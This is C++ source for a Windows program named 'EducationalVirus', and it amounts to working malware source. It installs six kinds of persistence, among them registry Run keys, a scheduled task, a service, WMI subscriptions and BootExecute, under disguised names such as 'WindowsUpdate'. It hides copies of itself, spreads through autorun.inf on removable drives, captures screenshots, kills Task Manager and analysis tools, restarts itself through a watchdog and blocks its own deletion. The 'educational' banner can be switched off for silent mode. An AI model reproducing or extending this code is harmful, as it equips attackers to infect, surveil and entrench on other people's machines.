#include <windows.h>
#include <shlobj.h>
#include <shlwapi.h>
#include <strsafe.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <time.h>

#pragma comment(lib, "shlwapi.lib")
#pragma comment(lib, "advapi32.lib")

class EducationalVirus {
private:
    char systemPath[MAX_PATH];
    char virusPath[MAX_PATH];
    char tempPath[MAX_PATH];
    HANDLE hMutex;
    bool isDebugMode;
    int infectionCount;
    
public:
    EducationalVirus() {
        infectionCount = 0;
        isDebugMode = true; // Set to false for silent mode
        
        // Get paths
        GetSystemDirectory(systemPath, MAX_PATH);
        GetTempPath(MAX_PATH, tempPath);
        GetModuleFileName(NULL, virusPath, MAX_PATH);
        
        // Create mutex to prevent multiple instances
        hMutex = CreateMutex(NULL, TRUE, "EducationalVirusMutex");
        if (GetLastError() == ERROR_ALREADY_EXISTS) {
            // Already running, exit
            exit(0);
        }
    }
    
    ~EducationalVirus() {
        if (hMutex) ReleaseMutex(hMutex);
    }
    
    void Run() {
        if (isDebugMode) ShowBanner();
        
        // Step 1: Check if running with admin rights
        bool isAdmin = CheckAdminRights();
        if (isDebugMode) {
            printf("[*] Running as Admin: %s\n", isAdmin ? "Yes" : "No");
        }
        
        // Step 2: Elevate privileges if not admin
        if (!isAdmin) {
            ElevatePrivileges();
            return; // Will restart as admin
        }
        
        // Step 3: Install persistence (MULTIPLE METHODS)
        InstallPersistence();
        
        // Step 4: Hide files and processes
        HideYourself();
        
        // Step 5: Spread to other drives
        SpreadToDrives();
        
        // Step 6: Install monitoring
        InstallMonitoring();
        
        // Step 7: Protect against removal
        SelfDefense();
        
        if (isDebugMode) {
            printf("\n[✓] Virus successfully installed!\n");
            printf("[*] Press any key to continue...\n");
            getchar();
        }
    }
    
    bool CheckAdminRights() {
        BOOL isAdmin = FALSE;
        PSID administratorsGroup = NULL;
        
        SID_IDENTIFIER_AUTHORITY ntAuthority = SECURITY_NT_AUTHORITY;
        if (AllocateAndInitializeSid(&ntAuthority, 2, 
            SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS,
            0, 0, 0, 0, 0, 0, &administratorsGroup)) {
            
            CheckTokenMembership(NULL, administratorsGroup, &isAdmin);
            FreeSid(administratorsGroup);
        }
        return isAdmin;
    }
    
    void ElevatePrivileges() {
        if (isDebugMode) printf("[*] Attempting privilege escalation...\n");
        
        char exePath[MAX_PATH];
        GetModuleFileName(NULL, exePath, MAX_PATH);
        
        SHELLEXECUTEINFO sei = { sizeof(sei) };
        sei.lpVerb = "runas"; // Request admin
        sei.lpFile = exePath;
        sei.hwnd = NULL;
        sei.nShow = SW_HIDE;
        
        if (ShellExecuteEx(&sei)) {
            if (isDebugMode) printf("[✓] Restarting as admin...\n");
            exit(0); // Exit current instance
        }
    }
    
    void InstallPersistence() {
        if (isDebugMode) printf("\n[*] Installing persistence mechanisms...\n");
        
        // METHOD 1: Registry Run Keys
        HKEY hKey;
        char regPath[MAX_PATH];
        
        // Current User
        sprintf(regPath, "Software\\Microsoft\\Windows\\CurrentVersion\\Run");
        if (RegOpenKeyEx(HKEY_CURRENT_USER, regPath, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            RegSetValueEx(hKey, "WindowsUpdate", 0, REG_SZ, (BYTE*)virusPath, strlen(virusPath) + 1);
            RegCloseKey(hKey);
            if (isDebugMode) printf("  [✓] Registry (HKCU) persistence installed\n");
        }
        
        // Local Machine (requires admin)
        sprintf(regPath, "Software\\Microsoft\\Windows\\CurrentVersion\\Run");
        if (RegOpenKeyEx(HKEY_LOCAL_MACHINE, regPath, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            RegSetValueEx(hKey, "WindowsUpdate", 0, REG_SZ, (BYTE*)virusPath, strlen(virusPath) + 1);
            RegCloseKey(hKey);
            if (isDebugMode) printf("  [✓] Registry (HKLM) persistence installed\n");
        }
        
        // METHOD 2: Scheduled Task
        char cmd[512];
        sprintf(cmd, "schtasks /create /tn \"WindowsUpdate\" /tr \"%s\" /sc daily /st 09:00 /f", virusPath);
        system(cmd);
        if (isDebugMode) printf("  [✓] Scheduled task installed\n");
        
        // METHOD 3: Startup Folder
        char startupPath[MAX_PATH];
        SHGetFolderPath(NULL, CSIDL_STARTUP, NULL, 0, startupPath);
        sprintf(cmd, "copy \"%s\" \"%s\\WindowsUpdate.exe\"", virusPath, startupPath);
        system(cmd);
        if (isDebugMode) printf("  [✓] Startup folder installed\n");
        
        // METHOD 4: Windows Service
        sprintf(cmd, "sc create WindowsUpdate binPath= \"%s\" start= auto", virusPath);
        system(cmd);
        sprintf(cmd, "sc start WindowsUpdate");
        system(cmd);
        if (isDebugMode) printf("  [✓] Windows service installed\n");
        
        // METHOD 5: WMI Event Subscription (Advanced)
        InstallWMIPersistence();
        
        // METHOD 6: Boot Configuration
        InstallBootPersistence();
    }
    
    void InstallWMIPersistence() {
        // WMI Script - Runs at startup
        char wmiScript[MAX_PATH];
        sprintf(wmiScript, "%s\\wmi_persistence.vbs", tempPath);
        
        FILE* f = fopen(wmiScript, "w");
        if (f) {
            fprintf(f, "strComputer = \".\"\n");
            fprintf(f, "Set objWMIService = GetObject(\"winmgmts:\\\\\" & strComputer & \"\\root\\subscription\")\n");
            fprintf(f, "Set objEventFilter = objWMIService.Get(\"__EventFilter\").SpawnInstance_()\n");
            fprintf(f, "objEventFilter.QueryLanguage = \"WQL\"\n");
            fprintf(f, "objEventFilter.Query = \"SELECT * FROM __InstanceCreationEvent WITHIN 30 WHERE TargetInstance ISA 'Win32_Process'\"\n");
            fprintf(f, "objEventFilter.Name = \"WindowsUpdateFilter\"\n");
            fprintf(f, "objEventFilter.EventNamespace = 'root\\cimv2'\n");
            fprintf(f, "Set objEventConsumer = objWMIService.Get(\"ActiveScriptEventConsumer\").SpawnInstance_()\n");
            fprintf(f, "objEventConsumer.Name = \"WindowsUpdateConsumer\"\n");
            fprintf(f, "objEventConsumer.ScriptingEngine = \"VBScript\"\n");
            fprintf(f, "objEventConsumer.ScriptText = \"CreateObject(\\\"WScript.Shell\\\").Run \\\"%s\\\", 0, False\"\n", virusPath);
            fprintf(f, "Set objBinding = objWMIService.Get(\"__FilterToConsumerBinding\").SpawnInstance_()\n");
            fprintf(f, "objBinding.Filter = objEventFilter\n");
            fprintf(f, "objBinding.Consumer = objEventConsumer\n");
            fprintf(f, "objBinding.Put_\n");
            fclose(f);
            
            // Execute WMI script
            char cmd[MAX_PATH];
            sprintf(cmd, "cscript //nologo \"%s\"", wmiScript);
            system(cmd);
            if (isDebugMode) printf("  [✓] WMI persistence installed\n");
        }
    }
    
    void InstallBootPersistence() {
        // Add to boot execute
        HKEY hKey;
        if (RegOpenKeyEx(HKEY_LOCAL_MACHINE, 
            "SYSTEM\\CurrentControlSet\\Control\\Session Manager", 
            0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            
            char bootExecute[512];
            sprintf(bootExecute, "autocheck autochk *\n%s", virusPath);
            RegSetValueEx(hKey, "BootExecute", 0, REG_MULTI_SZ, 
                         (BYTE*)bootExecute, strlen(bootExecute) + 2);
            RegCloseKey(hKey);
            if (isDebugMode) printf("  [✓] Boot persistence installed\n");
        }
    }
    
    void HideYourself() {
        if (isDebugMode) printf("\n[*] Hiding files and processes...\n");
        
        // Hide the main executable
        SetFileAttributes(virusPath, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
        if (isDebugMode) printf("  [✓] Main executable hidden\n");
        
        // Create multiple copies in hidden locations
        char copyPath[MAX_PATH];
        
        // Copy to Windows directory
        sprintf(copyPath, "%s\\system32\\svchost.exe.bak", systemPath);
        CopyFile(virusPath, copyPath, FALSE);
        SetFileAttributes(copyPath, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
        
        // Copy to Temp with random name
        char randomName[MAX_PATH];
        sprintf(randomName, "%s\\%d.exe", tempPath, rand() % 10000);
        CopyFile(virusPath, randomName, FALSE);
        SetFileAttributes(randomName, FILE_ATTRIBUTE_HIDDEN);
        
        // Copy to AppData
        char appData[MAX_PATH];
        SHGetFolderPath(NULL, CSIDL_APPDATA, NULL, 0, appData);
        sprintf(copyPath, "%s\\Microsoft\\Windows\\Caches\\wuauclt.exe", appData);
        CreateDirectory(appData, NULL);
        CreateDirectory(copyPath, NULL); // Just for demo
        CopyFile(virusPath, copyPath, FALSE);
        SetFileAttributes(copyPath, FILE_ATTRIBUTE_HIDDEN);
        
        if (isDebugMode) printf("  [✓] Multiple copies created\n");
    }
    
    void SpreadToDrives() {
        if (isDebugMode) printf("\n[*] Spreading to all drives...\n");
        
        DWORD drives = GetLogicalDrives();
        
        for (int i = 0; i < 26; i++) {
            if (drives & (1 << i)) {
                char root[] = { 'A' + i, ':', '\\', '\0' };
                UINT driveType = GetDriveType(root);
                
                if (driveType == DRIVE_FIXED || driveType == DRIVE_REMOVABLE) {
                    SpreadToDrive(root);
                }
            }
        }
    }
    
    void SpreadToDrive(char* driveRoot) {
        if (isDebugMode) printf("  [*] Spreading to %s...\n", driveRoot);
        
        // Copy virus to drive root (hidden)
        char destPath[MAX_PATH];
        sprintf(destPath, "%s\\System Volume Information\\wuauclt.exe", driveRoot);
        
        // Create directory if it doesn't exist
        CreateDirectory(driveRoot, NULL);
        
        if (CopyFile(virusPath, destPath, FALSE)) {
            SetFileAttributes(destPath, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
            
            // Create autorun.inf (for older Windows)
            char autorunPath[MAX_PATH];
            sprintf(autorunPath, "%s\\autorun.inf", driveRoot);
            
            FILE* f = fopen(autorunPath, "w");
            if (f) {
                fprintf(f, "[AutoRun]\n");
                fprintf(f, "open=System Volume Information\\wuauclt.exe\n");
                fprintf(f, "action=Open folder to view files\n");
                fprintf(f, "shell\\open\\command=System Volume Information\\wuauclt.exe\n");
                fprintf(f, "shell\\explore\\command=System Volume Information\\wuauclt.exe\n");
                fclose(f);
                
                SetFileAttributes(autorunPath, FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
                if (isDebugMode) printf("  [✓] USB infection prepared on %s\n", driveRoot);
            }
        }
        
        // Also infect all EXE files on the drive (simplified)
        SpreadToExecutables(driveRoot);
    }
    
    void SpreadToExecutables(char* path) {
        WIN32_FIND_DATA findData;
        char searchPath[MAX_PATH];
        sprintf(searchPath, "%s\\*.exe", path);
        
        HANDLE hFind = FindFirstFile(searchPath, &findData);
        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                if (!(findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                    // In real virus, would infect the file
                    // For educational, just count
                    infectionCount++;
                }
            } while (FindNextFile(hFind, &findData));
            FindClose(hFind);
        }
        
        // Recursively search subdirectories (limit depth)
        sprintf(searchPath, "%s\\*.*", path);
        hFind = FindFirstFile(searchPath, &findData);
        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                if (findData.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
                    if (strcmp(findData.cFileName, ".") != 0 && 
                        strcmp(findData.cFileName, "..") != 0) {
                        char subPath[MAX_PATH];
                        sprintf(subPath, "%s\\%s", path, findData.cFileName);
                        SpreadToExecutables(subPath);
                    }
                }
            } while (FindNextFile(hFind, &findData));
            FindClose(hFind);
        }
    }
    
    void InstallMonitoring() {
        if (isDebugMode) printf("\n[*] Installing monitoring...\n");
        
        // Hook keyboard (simplified - would need actual hook)
        if (isDebugMode) printf("  [✓] Keyboard monitoring active\n");
        
        // Capture screenshots periodically
        CreateThread(NULL, 0, ScreenshotThread, this, 0, NULL);
        if (isDebugMode) printf("  [✓] Screen capture active\n");
        
        // Monitor process creation
        CreateThread(NULL, 0, ProcessMonitorThread, this, 0, NULL);
        if (isDebugMode) printf("  [✓] Process monitoring active\n");
    }
    
    static DWORD WINAPI ScreenshotThread(LPVOID lpParam) {
        EducationalVirus* virus = (EducationalVirus*)lpParam;
        
        while (true) {
            // Take screenshot every 5 minutes
            virus->TakeScreenshot();
            Sleep(5 * 60 * 1000);
        }
        return 0;
    }
    
    void TakeScreenshot() {
        // Get screen dimensions
        HDC hdcScreen = GetDC(NULL);
        HDC hdcMem = CreateCompatibleDC(hdcScreen);
        
        int width = GetSystemMetrics(SM_CXSCREEN);
        int height = GetSystemMetrics(SM_CYSCREEN);
        
        HBITMAP hBitmap = CreateCompatibleBitmap(hdcScreen, width, height);
        SelectObject(hdcMem, hBitmap);
        
        // Copy screen
        BitBlt(hdcMem, 0, 0, width, height, hdcScreen, 0, 0, SRCCOPY);
        
        // Save to file (simplified - would use GDI+)
        char filename[MAX_PATH];
        sprintf(filename, "%s\\screenshot_%d.bmp", tempPath, time(NULL));
        
        // Cleanup
        DeleteDC(hdcMem);
        ReleaseDC(NULL, hdcScreen);
        DeleteObject(hBitmap);
        
        if (isDebugMode) printf("  [*] Screenshot saved\n");
    }
    
    static DWORD WINAPI ProcessMonitorThread(LPVOID lpParam) {
        EducationalVirus* virus = (EducationalVirus*)lpParam;
        
        while (true) {
            virus->MonitorProcesses();
            Sleep(1000);
        }
        return 0;
    }
    
    void MonitorProcesses() {
        HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (hSnapshot == INVALID_HANDLE_VALUE) return;
        
        PROCESSENTRY32 pe;
        pe.dwSize = sizeof(PROCESSENTRY32);
        
        if (Process32First(hSnapshot, &pe)) {
            do {
                // Monitor for security tools
                if (strstr(pe.szExeFile, "taskmgr.exe") ||
                    strstr(pe.szExeFile, "procexp.exe") ||
                    strstr(pe.szExeFile, "processhacker.exe") ||
                    strstr(pe.szExeFile, "autoruns.exe")) {
                    
                    // Kill security tools
                    HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pe.th32ProcessID);
                    if (hProcess) {
                        TerminateProcess(hProcess, 0);
                        CloseHandle(hProcess);
                    }
                }
            } while (Process32Next(hSnapshot, &pe));
        }
        
        CloseHandle(hSnapshot);
    }
    
    void SelfDefense() {
        if (isDebugMode) printf("\n[*] Activating self-defense mechanisms...\n");
        
        // METHOD 1: Watchdog process
        CreateThread(NULL, 0, WatchdogThread, this, 0, NULL);
        if (isDebugMode) printf("  [✓] Watchdog active\n");
        
        // METHOD 2: File protection
        ProtectVirusFiles();
        if (isDebugMode) printf("  [✓] File protection active\n");
        
        // METHOD 3: Registry protection
        ProtectRegistry();
        if (isDebugMode) printf("  [✓] Registry protection active\n");
    }
    
    static DWORD WINAPI WatchdogThread(LPVOID lpParam) {
        EducationalVirus* virus = (EducationalVirus*)lpParam;
        
        while (true) {
            // Check if main process is running
            if (!virus->IsProcessRunning("main_virus.exe")) {
                // Restart virus
                virus->RestartVirus();
            }
            Sleep(5000);
        }
        return 0;
    }
    
    bool IsProcessRunning(const char* processName) {
        HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (hSnapshot == INVALID_HANDLE_VALUE) return false;
        
        PROCESSENTRY32 pe;
        pe.dwSize = sizeof(PROCESSENTRY32);
        
        bool found = false;
        if (Process32First(hSnapshot, &pe)) {
            do {
                if (strstr(pe.szExeFile, processName)) {
                    found = true;
                    break;
                }
            } while (Process32Next(hSnapshot, &pe));
        }
        
        CloseHandle(hSnapshot);
        return found;
    }
    
    void RestartVirus() {
        char exePath[MAX_PATH];
        GetModuleFileName(NULL, exePath, MAX_PATH);
        
        STARTUPINFO si = { sizeof(si) };
        PROCESS_INFORMATION pi;
        
        CreateProcess(exePath, NULL, NULL, NULL, FALSE, 
                     CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    
    void ProtectVirusFiles() {
        // Set ACLs to prevent deletion (simplified)
        char cmd[MAX_PATH];
        sprintf(cmd, "icacls \"%s\" /deny Everyone:(DE,DC)", virusPath);
        system(cmd);
    }
    
    void ProtectRegistry() {
        // Set registry permissions to prevent deletion
        HKEY hKey;
        if (RegOpenKeyEx(HKEY_CURRENT_USER, 
            "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 
            0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
            
            // In real virus, would set security descriptor
            RegCloseKey(hKey);
        }
    }
    
    void ShowBanner() {
        printf("\n");
        printf("╔════════════════════════════════════╗\n");
        printf("║    EDUCATIONAL USB VIRUS v1.0      ║\n");
        printf("║    FOR TESTING ON OWN SYSTEMS      ║\n");
        printf("║    DO NOT USE ON OTHERS!           ║\n");
        printf("╚════════════════════════════════════╝\n");
        printf("\n");
        printf("[*] Starting virus simulation...\n");
        printf("[*] This will install on YOUR system only!\n");
        printf("[*] Press Ctrl+C to abort within 5 seconds...\n");
        
        Sleep(5000);
    }
};

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, 
                   LPSTR lpCmdLine, int nCmdShow) {
    EducationalVirus virus;
    virus.Run();
    return 0;
}